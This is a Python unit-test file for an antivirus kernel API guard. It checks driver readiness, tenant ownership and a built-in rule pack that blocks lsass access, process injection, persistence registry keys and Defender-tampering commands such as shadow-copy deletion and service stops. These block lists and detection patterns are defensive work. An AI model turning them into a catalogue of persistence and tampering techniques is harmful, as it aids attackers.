"""Unit tests for main-program direct DreamAVApiGuard system-tenant integration."""
from __future__ import annotations

import os

import pytest

from dreamav.guard import apiguard_rulepack as rulepack
from dreamav.guard.api_defense import ApiDefenseManager
from dreamav.guard.kernel_api_guard import (
    KernelApiGuardService,
    builtin_rule_summaries,
    builtin_system_rules,
    kernel_event_audit,
    kernel_event_to_api_call,
)
from dreamav.ipc import protocol as p
from dreamav.r0 import api_guard_client as ag


@pytest.fixture(autouse=True)
def _offline_api_guard(monkeypatch):
    def no_device(*args, **kwargs):
        pytest.fail("unit tests must not open a real DreamAVApiGuard device")

    monkeypatch.setattr(ag.ApiGuardClient, "open", no_device)
    monkeypatch.setattr(ag, "current_user_sid", lambda: "S-1-5-21-9999-1001")
    monkeypatch.setattr(ag, "_drive_native_prefix", lambda drive: r"\Device\TestVolume" + drive[0])
    monkeypatch.setattr(ag, "_DRIVE_REVERSE_CACHE", None)


class FakeError(Exception):
    def __init__(self, message: str = "fake error", winerror: int | None = None):
        super().__init__(message)
        self.winerror = winerror


class FakeApiGuardClient:
    """In-memory single-tenant fake for exercising KernelApiGuardService."""

    def __init__(self, *, version=None, anchor_pid: int = 0,
                 fail_open: int | None = None, fail_set_rules: int | None = None):
        self.version_info = {
            "abi_version": 1, "driver_version": "1.8.1", "max_rules": 512,
            "driver_version_code": 0x00010801,
            "max_events": 128, "event_batch": 16, "callback_mask": 0x3F,
            "max_owners": 2, "events_per_owner": 64,
        }
        if version:
            self.version_info.update(version)
        self.anchor_pid = anchor_pid
        self.fail_open = fail_open
        self.fail_set_rules = fail_set_rules
        self.opened = False
        self.read_only = False
        self.status_overrides = {}
        self.closed = False
        self.open_fallback = None
        self.mode = "monitor"
        self.rules: list[dict] = []
        self.rules_generation = 0
        self.events: list[dict] = []
        self.calls: list[str] = []
        self.checks = {"process_access": 0, "registry": 0, "process_create": 0}
        self.blocked_counts = {"process_access": 0, "registry": 0, "process_create": 0}

    def open(self, fallback_read_only: bool = True):
        self.calls.append("open")
        self.open_fallback = fallback_read_only
        if self.fail_open is not None:
            raise FakeError("open denied", winerror=self.fail_open)
        self.opened = True
        return self

    def close(self):
        self.calls.append("close")
        self.closed = True

    def version(self):
        self.calls.append("version")
        return dict(self.version_info)

    def status(self, owner_id=ag.OWNER_SYSTEM):
        self.calls.append("status")
        blocked = self.blocked_counts
        return {
            "abi_version": 1, "driver_version": self.version_info["driver_version"],
            "driver_version_code": self.version_info["driver_version_code"],
            "enabled": True, "mode": self.mode, "mode_code": ag.MODE_VALUES[self.mode],
            "rule_count": len(self.rules), "rule_generation": self.rules_generation,
            "process_rule_count": sum(1 for r in self.rules if r.get("type") == ag.RULE_PROCESS_ACCESS),
            "registry_rule_count": sum(1 for r in self.rules if r.get("type") == ag.RULE_REGISTRY),
            "process_create_rule_count": sum(
                1 for r in self.rules if r.get("type") == ag.RULE_PROCESS_CREATE),
            "event_count": len(self.events), "event_capacity": 64,
            "event_dropped": 0,
            "process_access_checks": self.checks["process_access"],
            "process_access_blocked": blocked["process_access"],
            "registry_checks": self.checks["registry"], "registry_blocked": blocked["registry"],
            "process_create_checks": self.checks["process_create"],
            "process_create_blocked": blocked["process_create"],
            "callback_mask": 0x3F, "callback_names": [
                "process_handle", "thread_handle", "registry", "process_create",
                "image_load", "thread_create"],
            "anchor_pid": self.anchor_pid,
            "last_error": 0, "block_owner_mask": 1 if self.mode == "block" else 0,
            "block_owner_mask_hex": "0x00000001" if self.mode == "block" else "0x00000000",
            "block_owner_names": ["system"] if self.mode == "block" else [],
            "owner_id": ag.OWNER_SYSTEM, "owner": "system", "scope": "tenant",
            **self.status_overrides,
        }

    def set_rules(self, rules):
        self.calls.append("set_rules")
        if self.fail_set_rules is not None:
            raise FakeError("insufficient resources", winerror=self.fail_set_rules)
        self.rules = ag.normalize_rules(rules)
        for row in self.rules:
            row["owner_id"] = ag.OWNER_SYSTEM
        self.rules_generation += 1
        return self.status()

    def set_mode(self, mode):
        self.calls.append(f"set_mode:{mode}")
        from dreamav.r0.api_guard_client import MODE_VALUES

        if mode not in MODE_VALUES:
            raise ValueError("mode must be monitor or block")
        self.mode = mode
        return self.status()

    def clear_rules(self):
        self.calls.append("clear_rules")
        self.rules = []
        self.rules_generation += 1
        return self.status()

    def clear_events(self):
        self.calls.append("clear_events")
        self.events.clear()
        return self.status()

    def set_anchor(self, process_id=0):
        self.calls.append(f"set_anchor:{process_id}")
        self.anchor_pid = int(process_id)
        return self.status()

    def get_events(self, limit=16):
        self.calls.append(f"get_events:{limit}")
        rows = self.events[:max(0, int(limit))]
        del self.events[:len(rows)]
        for row in rows:
            etype = str(row.get("type") or "")
            if etype in self.checks:
                self.checks[etype] += 1
                if row.get("blocked"):
                    self.blocked_counts[etype] += 1
        return {"events": rows, "count": len(rows), "dropped": 0}


@pytest.mark.parametrize(("field", "bad_value"), [
    ("abi_version", True), ("abi_version", 2), ("driver_version", "1.8.0"),
    ("driver_version_code", 0x00010800), ("max_rules", 1024), ("max_owners", 1),
    ("max_events", 64), ("events_per_owner", 32), ("event_batch", 32),
    ("callback_mask", 0x1F), ("callback_mask", 0x7F), ("callback_mask", None),
])
def test_readiness_rejects_bad_version_before_tenant_access(field, bad_value):
    fake = FakeApiGuardClient(version={field: bad_value})
    assert field in ag.readiness_error(fake.version_info)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, rules=[])
    assert status["available"] and status["degraded"] and not status["compatible"]
    assert not status["owned"] and not status["ready"] and not status["active"]
    assert fake.calls == ["open", "version", "close"]


@pytest.mark.parametrize("change", [
    {"abi_version": 2}, {"driver_version": "1.8.0"}, {"driver_version_code": 0x00010800},
    {"callback_mask": 0x37}, {"enabled": False}, {"mode": "unknown:3"},
    {"rule_count": -1}, {"rule_count": True}, {"rule_count": 481},
])
def test_readiness_rejects_bad_status_before_claim(change):
    fake = FakeApiGuardClient()
    fake.status_overrides.update(change)
    assert not ag.readiness_error(fake.version_info)
    assert ag.readiness_error(fake.version_info, fake.status())
    fake.calls.clear()
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, rules=[])
    assert status["conflict"] == "driver_not_ready" and status["last_error"]
    assert not status["compatible"] and not status["owned"] and not status["ready"]
    assert fake.calls == ["open", "version", "status", "close"]


def test_api_probe_reports_device_readiness_and_installed_rules_separately(monkeypatch):
    fake = FakeApiGuardClient()
    monkeypatch.setattr(ag, "ApiGuardClient", lambda *args, **kwargs: fake)
    fake.read_only = True
    result = ag.probe(owner_id=ag.OWNER_SYSTEM)
    assert result["available"] and result["read_only"] and result["enabled"] and result["ready"]
    assert not result["active"] and not result["error"] and not result["degraded"]
    fake.rules = [{}]
    assert ag.probe(owner_id=ag.OWNER_SYSTEM)["active"]
    fake.status_overrides["last_error"] = 0xC000009A
    result = ag.probe(owner_id=ag.OWNER_SYSTEM)
    assert result["ready"] and result["active"] and result["degraded"]
    fake.status_overrides["callback_mask"] = 0x1F
    result = ag.probe(owner_id=ag.OWNER_SYSTEM)
    assert result["available"] and result["degraded"] and "callback_mask" in result["error"]
    assert not result["ready"] and not result["active"]
    assert set(fake.calls) == {"open", "status", "version", "close"}


@pytest.mark.parametrize("failure", ["open", "version", "status"])
def test_api_probe_failure_distinguishes_unavailable_and_unverifiable(monkeypatch, failure):
    fake = FakeApiGuardClient()
    monkeypatch.setattr(ag, "ApiGuardClient", lambda *args, **kwargs: fake)

    def fail(*args, **kwargs):
        raise FakeError("read failed")

    monkeypatch.setattr(fake, failure, fail)
    status = ag.probe()
    assert status["available"] == (failure != "open")
    assert not status["ready"] and not status["active"] and "read failed" in status["error"]
    assert fake.closed


@pytest.mark.parametrize("failure", ["version", "status", "set_anchor"])
def test_service_failed_claim_never_rolls_back_existing_state(monkeypatch, failure):
    fake = FakeApiGuardClient()
    fake.rules, fake.events = [{"prior": True}], [{"prior": True}]

    def fail(*args):
        raise FakeError("cannot confirm ownership")

    monkeypatch.setattr(fake, failure, fail)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, rules=[])
    assert not status["owned"] and not status["ready"] and status["degraded"]
    assert fake.rules == fake.events == [{"prior": True}]
    assert fake.closed and set(fake.calls) <= {"open", "version", "status", "close"}


@pytest.mark.parametrize("change", [
    {"owner_id": ag.OWNER_PARTNER}, {"owner_id": False}, {"scope": "global"},
    {"anchor_pid": None}, {"anchor_pid": -1},
])
def test_service_rejects_unverified_tenant_before_claim(change):
    fake = FakeApiGuardClient()
    fake.status_overrides.update(change)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, rules=[])
    assert not status["owned"] and not status["ready"] and status["last_error"]
    assert fake.calls == ["open", "version", "status", "close"]


def test_service_refuses_lost_anchor_during_claim(monkeypatch):
    fake = FakeApiGuardClient()

    def race(process_id):
        fake.anchor_pid = process_id + 1
        return fake.status()

    monkeypatch.setattr(fake, "set_anchor", race)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, rules=[])
    assert not status["ready"] and not status["owned"] and status["degraded"]
    assert fake.anchor_pid == os.getpid() + 1
    assert set(fake.calls) == {"open", "status", "version", "close"}


@pytest.mark.parametrize("operation", ["poll_once", "apply_mode", "refresh_rules", "stop"])
@pytest.mark.parametrize("change", [{"anchor_pid": 99999}, {"callback_mask": 0x1F}])
def test_service_verifies_live_state_before_consuming_events_or_writing(operation, change):
    fake = FakeApiGuardClient()
    service = KernelApiGuardService(client_factory=lambda: fake, current_pid=1234)
    started = service.start(start_thread=False, rules=[])
    assert started["ready"] and not started["active"] and not started["degraded"]
    fake.events = [{"prior": True}]
    fake.calls.clear()
    fake.status_overrides.update(change)
    if operation == "apply_mode":
        service.apply_mode("monitor")
    else:
        getattr(service, operation)()
    status = service.status()
    assert not status["ready"] and not status["active"] and status["degraded"]
    assert not status["owned"] and not status["running"] and status["last_error"]
    assert status["callback_mask"] == 0 and not status["callback_names"]
    assert fake.events == [{"prior": True}]
    assert fake.calls == ["status", "close"]


def test_service_reports_actual_policy_without_adopting_it():
    fake = FakeApiGuardClient()
    service = KernelApiGuardService(client_factory=lambda: fake)
    assert service.start(start_thread=False, mode="monitor", rules=[])["ready"]
    fake.mode = "block"
    assert service.poll_once() == []
    status = service.status()
    assert status["requested_mode"] == "monitor" and status["mode"] == "block"
    assert not status["ready"] and status["degraded"]
    assert not any(c.startswith("get_events:") for c in fake.calls)


def _kernel_registry_event(**overrides):
    row = {
        "unix_ms": 1700000000000, "time": "2023-11-14T22:13:20Z",
        "type": "registry", "type_code": ag.RULE_REGISTRY,
        "action": "block", "action_code": ag.ACTION_BLOCK,
        "operation": ag.REG_OP_SET_VALUE, "operation_names": ["set_value"],
        "rule_index": 9, "owner_id": 0, "owner": "system",
        "caller_pid": 4321, "target_pid": 0,
        "original_access": 0, "applied_access": 0,
        "result_status": ag.STATUS_ACCESS_DENIED, "blocked": True,
        "flags": 0, "flag_names": [],
        "caller": r"C:\Users\Public\dropper.exe",
        "target": r"HKCU\Software\Classes\ms-settings\Shell\Open\command",
        "extra": "", "caller_native": "", "target_native": "",
    }
    row.update(overrides)
    return row


def _kernel_process_event(**overrides):
    row = {
        "unix_ms": 1700000000000, "time": "2023-11-14T22:13:20Z",
        "type": "process_access", "type_code": ag.RULE_PROCESS_ACCESS,
        "action": "block", "action_code": ag.ACTION_BLOCK,
        "operation": ag.PROC_OP_CREATE, "operation_names": ["create"],
        "rule_index": 0, "owner_id": 0, "owner": "system",
        "caller_pid": 4321, "target_pid": 500,
        "original_access": 0x1010, "applied_access": 0,
        "result_status": ag.STATUS_ACCESS_DENIED, "blocked": True,
        "flags": 0, "flag_names": [],
        "caller": r"C:\Windows\System32\cmd.exe",
        "target": r"C:\Windows\System32\lsass.exe",
        "extra": "", "caller_native": "", "target_native": "",
    }
    row.update(overrides)
    return row


def test_builtin_rules_are_bounded_low_noise_and_normalizable():
    from collections import Counter

    rules = builtin_system_rules()
    assert len(rules) == len(builtin_rule_summaries()) == 436
    assert sum(1 for r in rules if r["action"] == "block") == 346
    counts = Counter((r["type"], r["action"]) for r in rules)
    assert counts[("process_access", "block")] == 55
    assert counts[("registry", "block")] == 60
    assert counts[("process_create", "block")] == 231
    assert counts[("process_access", "monitor")] == 1
    assert counts[("registry", "monitor")] == 33
    assert counts[("process_create", "monitor")] == 24
    assert counts[("kernel_image", "monitor")] == 7
    assert counts[("thread_create", "monitor")] == 25
    assert counts[("kernel_image", "block")] == 0
    assert counts[("thread_create", "block")] == 0
    # PROCESS_TERMINATE(0x1) must be in the rule strip mask; otherwise the
    # driver sees zero intersection for terminate-only opens and both block
    # and monitor rules silently miss them.
    assert rulepack.PROCESS_STRIP_MASK & 0x1
    assert rulepack.PROCESS_STRIP_MASK == 0x7B
    assert rules[0]["access_mask"] & 0x1
    assert next(r for r in rules if r["target"] == "lsa*.exe")["access_mask"] == rulepack.PROCESS_STRIP_MASK
    normalized = ag.normalize_rules(rules)
    assert len(normalized) == 436
    signatures = {
        (r["type"], r["action"], r["caller"], r["target"], r["value"],
         r.get("operations"), r.get("access_mask"))
        for r in normalized
    }
    assert len(signatures) == 436
    # block rules stay ahead of monitor rules within each type so narrow blocks
    # are never shadowed by broader monitor rules of the same type.
    for rule_type in ("process_access", "registry", "process_create"):
        indices = [i for i, r in enumerate(rules) if r["type"] == rule_type]
        block_indices = [i for i in indices if rules[i]["action"] == "block"]
        monitor_indices = [i for i in indices if rules[i]["action"] == "monitor"]
        assert block_indices and monitor_indices
        assert max(block_indices) < min(monitor_indices)
    # Each block rule is a high-confidence single-action target.
    blocked_targets = {str(r["target"]).lower() for r in rules if r["action"] == "block"}
    assert "lsa*.exe" in blocked_targets
    assert {"winlogon.exe", "services.exe", "wininit.exe", "csrss.exe", "smss.exe"} <= blocked_targets
    assert {"msmpeng.exe", "mpdefendercoreservice.exe",
            "securityhealthservice.exe", "*sense*.exe"} <= blocked_targets
    for target in ("winlogon.exe", "services.exe", "wininit.exe", "csrss.exe", "smss.exe"):
        assert next(r for r in rules if r["action"] == "block" and r["target"] == target)["access_mask"] == rulepack.PROCESS_STRIP_MASK
    assert not any(r["type"] == "process_access" and r["action"] == "monitor"
                   and r["target"] in {"winlogon.exe", "services.exe", "wininit.exe", "csrss.exe", "smss.exe"}
                   for r in rules)
    assert rulepack.INJECTION_STRIP_MASK == 0x7A
    assert rulepack.INJECTION_TARGET_MASK == 0x6A
    assert rulepack.INJECTION_WRITE_MASK == 0x2A
    assert rulepack.INJECTION_WRITE_MASK & 0x40 == 0
    pa_blocks = [r for r in rules if r["type"] == "process_access" and r["action"] == "block"]
    pa_block_rows = {(r["caller"].lower(), r["target"].lower(), r["access_mask"]) for r in pa_blocks}
    for caller in ("p*w*sh*.exe", "*script.exe",
                   "mshta.exe", "rundll32.exe", "regsvr32.exe",
                   "winword.exe", "excel.exe", "outlook.exe",
                   "powerpnt.exe", "msaccess.exe", "onenote.exe", "mspub.exe"):
        assert (caller, "*", rulepack.INJECTION_STRIP_MASK) in pa_block_rows
    assert not any(c in ("powershell.exe", "pwsh.exe", "powershell_ise.exe")
                   for c, _, _ in pa_block_rows)
    for caller in ("msedge*.exe", "chrome.exe", "python*.exe", "node.exe",
                   "w3wp.exe", "installutil.exe", "msbuild.exe",
                   "regasm.exe", "regsvcs.exe", "msiexec.exe", "explorer.exe"):
        assert (caller, "*", rulepack.INJECTION_WRITE_MASK) in pa_block_rows
        assert (caller, "*", rulepack.INJECTION_TARGET_MASK) not in pa_block_rows
    # Fused basename patterns replace separate per-binary rules.
    for old in ("wscript.exe", "cscript.exe", "msedge.exe"):
        assert old not in {c for c, _, _ in pa_block_rows}
    assert "python.exe" not in {c for c, _, _ in pa_block_rows}
    assert "pythonw.exe" not in {c for c, _, _ in pa_block_rows}
    for caller in (r"*\Users\Public\*", r"*\Downloads\*"):
        assert (caller.lower(), "*", rulepack.INJECTION_STRIP_MASK) in pa_block_rows
    # Fused: a single *\Temp\* path caller rule covers Windows\Temp and
    # AppData\Local\Temp and any other Temp staging directory.
    assert (r"*\temp\*", "*", rulepack.INJECTION_WRITE_MASK) in pa_block_rows
    assert not any(c.lower() in (r"*\windows\temp\*", r"*\appdata\local\temp\*")
                   for c, _, _ in pa_block_rows)
    injection_targets = (
        "dwm.exe", "SgrmBroker.exe",
        "Spp*.exe", "taskhostw.exe", "runtimebroker.exe",
        "sihost.exe", "svchost.exe", "Search*.exe", "wmiprvse.exe", "spoolsv.exe",
        "MpCmdRun.exe",
        "userinit.exe", "smartscreen.exe",
        "LockApp.exe",
    )
    for target in injection_targets:
        assert ("*", target.lower(), rulepack.INJECTION_TARGET_MASK) in pa_block_rows
    for fused in ("Spp*.exe", "Search*.exe"):
        assert ("*", fused.lower(), rulepack.INJECTION_TARGET_MASK) in pa_block_rows
    # 1.21: the legacy exact NisSrv.exe 0x6A target rule missed modern
    # WdNisSrv.exe. It is fused into a full-mask *NisSrv.exe core block rule
    # (PROCESS_STRIP_MASK is a strict superset of INJECTION_TARGET_MASK).
    for nis_target in ("nissrv.exe", "wdnissrv.exe"):
        assert ("*", nis_target, rulepack.INJECTION_TARGET_MASK) not in pa_block_rows
    assert ("*", "*nissrv.exe", rulepack.PROCESS_STRIP_MASK) in pa_block_rows
    # 1.20: these three targets already have a full-mask core block rule
    # (PROCESS_STRIP_MASK 0x7B is a superset of INJECTION_TARGET_MASK 0x6A);
    # the narrower duplicate target rules were removed without losing coverage.
    for deduped in ("logonui.exe", "consent.exe", "*sense*.exe"):
        assert ("*", deduped, rulepack.INJECTION_TARGET_MASK) not in pa_block_rows
        assert any(r["type"] == "process_access" and r["action"] == "block"
                   and r["caller"] == "*" and r["target"].lower() == deduped
                   and r["access_mask"] == rulepack.PROCESS_STRIP_MASK
                   for r in rules), deduped
    for removed in ("senseir.exe", "sensecncproxy.exe", "sppsvc.exe",
                    "sppextcomobj.exe", "searchindexer.exe", "searchprotocolhost.exe"):
        assert ("*", removed, rulepack.INJECTION_TARGET_MASK) not in pa_block_rows
    assert {r["target"].lower() for r in rules
            if r["type"] == "process_access" and r["action"] == "monitor"} == {
        "explorer.exe",
    }
    assert ("*", "svchost.exe", rulepack.INJECTION_TARGET_MASK) in pa_block_rows
    # Narrow blocks stay ahead of broad monitors in rule order.  Driver 1.7.1
    # also skips rules whose access mask does not intersect DesiredAccess, so a
    # zero-intersection rule can no longer shadow a later rule in the tenant.
    first_caller = next(i for i, r in enumerate(pa_blocks) if r["caller"] != "*")
    last_caller = max(i for i, r in enumerate(pa_blocks) if r["caller"] != "*")
    first_injection_target = min(
        i for i, r in enumerate(pa_blocks)
        if r["caller"] == "*" and r["access_mask"] == rulepack.INJECTION_TARGET_MASK
    )
    assert all(r["access_mask"] == rulepack.PROCESS_STRIP_MASK
               for r in pa_blocks[:first_caller])
    full_caller_count = (len(rulepack._INJECTION_CALLERS_FULL)
                         + len(rulepack._INJECTION_CALLER_PATHS_FULL))
    assert all(r["access_mask"] == rulepack.INJECTION_STRIP_MASK
               for r in pa_blocks[first_caller:first_caller + full_caller_count])
    assert all(r["access_mask"] == rulepack.INJECTION_STRIP_MASK
               for r in pa_blocks[first_caller:last_caller + 1]
               if r["caller"] in rulepack._INJECTION_CALLERS_FULL)
    assert last_caller < first_injection_target
    assert any("image file execution options" in t.lower() for t in blocked_targets)
    assert any(t.endswith(r"\*ms-settings\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\*mscfile\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\*exefile\shell\*\command") for t in blocked_targets)
    assert not any(t.endswith(r"\exefile\shell\runas\command") for t in blocked_targets)
    assert not any(t.endswith(r"\exefile\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\*ms-msdt\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\*search-ms\shell\open\command") for t in blocked_targets)
    assert any(t.endswith(r"\*folder\shell\open\command") for t in blocked_targets)
    assert any("silentprocessexit" in t.lower() for t in blocked_targets)
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "schtasks.exe") == 9
    assert not any(r["type"] == "process_create" and r["action"] == "block"
                   and r["target"] == "schtasks.exe" and r["value"] == "* -enc*"
                   for r in rules)
    # 1.23: 52 sc config / Set-Service disabled/manual rules were folded
    # into the ControlSet-wildcard Start registry blocks; stop rules remain.
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "sc.exe") == 17
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "wbadmin.exe") == 3
    assert sum(1 for r in rules if r["action"] == "block"
               and str(r["target"]).lower() == "bcdedit.exe") == 5
    assert "vssadmin.exe" in blocked_targets
    # 1.23: registry rules use *ControlSet* so the driver's raw
    # CmCallbackGetKeyObjectIDEx path (ControlSetNNN) actually matches.
    assert not any("currentcontrolset" in str(r["target"]).lower()
                   for r in rules if r["type"] == "registry")
    # Registry value rules must target the value's owning key (no stray trailing \*),
    # otherwise driver wildcard matching never sees Run/Winlogon/Lsa writes.
    targets = {str(r["target"]) for r in rules}
    assert r"HKLM\SYSTEM\*ControlSet*\Control\Lsa*" in targets
    assert r"HKLM\SOFTWARE\*Microsoft\Windows Defender*" in targets
    assert r"\Registry\*\*Software\*Microsoft\Windows\CurrentVersion\*Run*" in targets
    assert r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon*" in targets
    assert r"HKLM\SYSTEM\*ControlSet*\Control\Session Manager*" in targets
    assert r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache*" in targets
    assert r"HKLM\SYSTEM\*ControlSet*\Control\Print\Monitors*" in targets
    assert r"HKLM\SOFTWARE\*Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects*" in targets
    assert r"HKLM\SYSTEM\*ControlSet*\Services\*" in targets
    assert r"\Registry\*\*Classes\*CLSID\*\*Server32" in targets
    assert r"\Registry\Machine\*\*Firewall*" in targets
    # Round 14 fusions/drops: old split COM Server32 and firewall monitors,
    # plus low-value CurVer / ExtensionInstallForcelist monitors, are gone.
    for retired_target in (
        r"HKU\*\Software\Classes\CLSID\*\*Server32",
        r"HKLM\SOFTWARE\Classes\*CLSID\*\*Server32",
        r"HKU\*\Software\Classes\ms*\CurVer",
        r"HKLM\SOFTWARE\Policies\*\ExtensionInstallForcelist*",
        r"HKLM\SOFTWARE\Policies\Microsoft\WindowsFirewall*",
        r"HKLM\SYSTEM\*ControlSet*\Services\SharedAccess\Parameters\FirewallPolicy*",
    ):
        assert retired_target not in targets
    assert r"HKLM\SAM*" in targets and r"\Registry\*" in targets
    assert r"HKLM\SYSTEM\*ControlSet*\Control\Session Manager\AppCertDlls" in targets
    appcert = next(r for r in rules if r["type"] == "registry"
                   and r["target"].lower().endswith(r"\session manager\appcertdlls"))
    assert appcert["action"] == "block"
    # Winlogon Userinit value write is blocked; whole Winlogon key remains monitored.
    userinit_block = next(r for r in rules if r["type"] == "registry"
                          and r["action"] == "block"
                          and r["target"].endswith(r"\CurrentVersion\Winlogon"))
    assert userinit_block["value"] == "Userinit"
    assert userinit_block["operations"] == ["set_value"]
    assert any(r["type"] == "registry" and r["action"] == "monitor"
               and r["target"].endswith(r"\CurrentVersion\Winlogon*") for r in rules)
    # Round 16: trailing * on the Winlogon monitor also covers subkeys (Notify).
    import fnmatch
    winlogon_monitor = next(r for r in rules if r["type"] == "registry"
                            and r["action"] == "monitor"
                            and r["target"].endswith(r"\CurrentVersion\Winlogon*"))
    assert fnmatch.fnmatchcase(
        r"\registry\machine\software\microsoft\windows nt\currentversion\winlogon\notify",
        ag.registry_pattern_to_native(winlogon_monitor["target"]).lower())
    # AppInit_DLLs/LoadAppInit_DLLs value write is blocked; COM per-user TreatAs
    # is blocked (no longer monitor-only).
    appinit_block = next(r for r in rules if r["type"] == "registry"
                         and r["action"] == "block"
                         and r["value"] == "*AppInit_DLLs*")
    assert appinit_block["operations"] == ["set_value"]
    assert appinit_block["target"] == r"HKLM\SOFTWARE\*Microsoft\Windows NT\CurrentVersion\Windows"
    assert r"HKU\*\Software\Classes\CLSID\*\TreatAs" in targets
    treatas = next(r for r in rules if r["type"] == "registry"
                   and r["target"] == r"HKU\*\Software\Classes\CLSID\*\TreatAs")
    assert treatas["action"] == "block"
    # No built-in rule may use HKCU: the client expands HKCU only to the
    # uploading process SID, missing other users and SYSTEM service contexts.
    assert not any(str(r.get("target", "")).upper().startswith("HKCU\\") for r in rules)
    normalized_targets = {r["target"] for r in normalized if r["type"] == ag.RULE_REGISTRY}
    fused_run = r"\Registry\*\*Software\*Microsoft\Windows\CurrentVersion\*Run*"
    assert fused_run in normalized_targets
    assert r"\Registry\User\*\Software\Microsoft\Windows\CurrentVersion\*Run*" not in normalized_targets
    # The fused native pattern covers HKLM, WOW6432Node and every loaded user
    # hive, including Run/Policies\Explorer\Run variants.
    import fnmatch
    for path in (
        r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        r"\Registry\Machine\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
        r"\Registry\User\S-1-5-21-9999-1001\Software\Microsoft\Windows\CurrentVersion\Run",
        r"\Registry\User\S-1-5-21-9999-1001\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
    ):
        assert fnmatch.fnmatchcase(path.lower(), fused_run.lower()), path
    # High-confidence parent/script-host chains stay ahead of monitor rules.
    process_create_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                             for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    assert ("lsass.exe", "*", "*") in process_create_blocks
    for caller in ("winword.exe", "excel.exe", "outlook.exe", "powerpnt.exe",
                   "msedge*.exe", "chrome.exe", "firefox.exe"):
        assert (caller, "p*w*sh*.exe", "*") in process_create_blocks
        assert (caller, "p*w*sh*.exe", "* -enc*") not in process_create_blocks
    assert ("msedge.exe", "p*w*sh*.exe", "*") not in process_create_blocks
    # PowerShell Desktop + PowerShell 7 fused onto one target basename wildcard.
    assert ("*", "p*w*sh*.exe", "*win32_shadowcopy*delete*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-mppreference*-disable*true*") in process_create_blocks
    assert not any(t in ("powershell.exe", "pwsh.exe") for _, t, _ in process_create_blocks)
    for bcd in ("*deletevalue*recoveryenabled*", "*deletevalue*bootstatuspolicy*"):
        assert ("*", "bcdedit.exe", bcd) in process_create_blocks
    for caller in ("winlogon.exe", "spoolsv.exe"):
        assert (caller, "mshta.exe", "*") in process_create_blocks
        assert (caller, "rundll32.exe", "*") in process_create_blocks
        assert (caller, "*script.exe", "*") in process_create_blocks
        assert (caller, "wscript.exe", "*") not in process_create_blocks
    for target in ("cmd.exe", "p*w*sh*.exe", "*script.exe", "mshta.exe", "rundll32.exe"):
        assert ("services.exe", target, "*") in process_create_blocks
    assert ("services.exe", "wscript.exe", "*") not in process_create_blocks
    for target in ("cmd.exe", "p*w*sh*.exe", "*script.exe", "mshta.exe",
                   "regsvr32.exe", "rundll32.exe"):
        assert ("svchost.exe", target, "*") in process_create_blocks
    assert ("svchost.exe", "wscript.exe", "*") not in process_create_blocks
    assert ("*script.exe", "p*w*sh*.exe", "* -enc*") in process_create_blocks
    assert ("mshta.exe", "p*w*sh*.exe", "* -enc*") in process_create_blocks
    assert ("winlogon.exe", "p*w*sh*.exe", "*") in process_create_blocks
    assert ("spoolsv.exe", "p*w*sh*.exe", "*") in process_create_blocks
    assert not any(c in ("wscript.exe", "cscript.exe") for c, _, _ in process_create_blocks)
    assert ("*", "p*w*sh*.exe", "*set-mppreference*-disable*") not in process_create_blocks
    # Defender tamper actions upgraded from monitor to block.
    assert ("*", "sc.exe", "*stop*wscsvc*") in process_create_blocks
    assert ("*", "sc.exe", "*stop*security*service*") in process_create_blocks
    assert next(
        r for r in rules
        if r["type"] == "registry" and r["action"] == "block"
        and r["target"].lower().endswith(r"\services\securityhealthservice")
        and r["operations"] == ["delete_key"]
    )
    # 1.23: startup demotion uses ControlSet-wildcard Start registry blocks;
    # the retired command-line rules must stay gone to avoid double coverage.
    for service in ("wscsvc", "securityhealthservice"):
        assert next(
            r for r in rules
            if r["type"] == "registry" and r["action"] == "block"
            and r["target"].lower() == fr"hklm\system\*controlset*\services\{service}"
            and r["value"] == "Start"
        )["operations"] == ["set_value", "delete_value"]
    assert ("*", "sc.exe", "*config*wscsvc*start*=*disabled*") not in process_create_blocks
    assert ("*", "sc.exe", "*config*securityhealthservice*start*=*disabled*") not in process_create_blocks
    # Sense/NisSrv terminate is already enforced by process_access 0x7B; their
    # redundant taskkill rules were removed in round 14.
    assert not any(t == "taskkill.exe" and
                   ("sense" in v or "nissrv" in v)
                   for _, t, v in process_create_blocks)
    assert ("*", "net*.exe", "*stop*defend*") in process_create_blocks
    assert ("*", "net*.exe", "*stop*w*defend*") not in process_create_blocks
    # Round 16 / 1.22: net stop and PowerShell accept display names; defend*
    # covers both WinDefend and Win11's "Microsoft Defender ..." display name.
    # Taskkill blocks for MsMpEng / SecurityHealthService were retired because
    # process_access 0x7B already blocks terminate handles from every caller.
    assert ("*", "taskkill.exe", "*msmpeng.exe*") not in process_create_blocks
    assert ("*", "taskkill.exe", "*securityhealthservice.exe*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*stop-service*defend*") in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*stop-service*w*defend*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*defend*disabled*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*disabled*defend*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*defend*stop*") in process_create_blocks
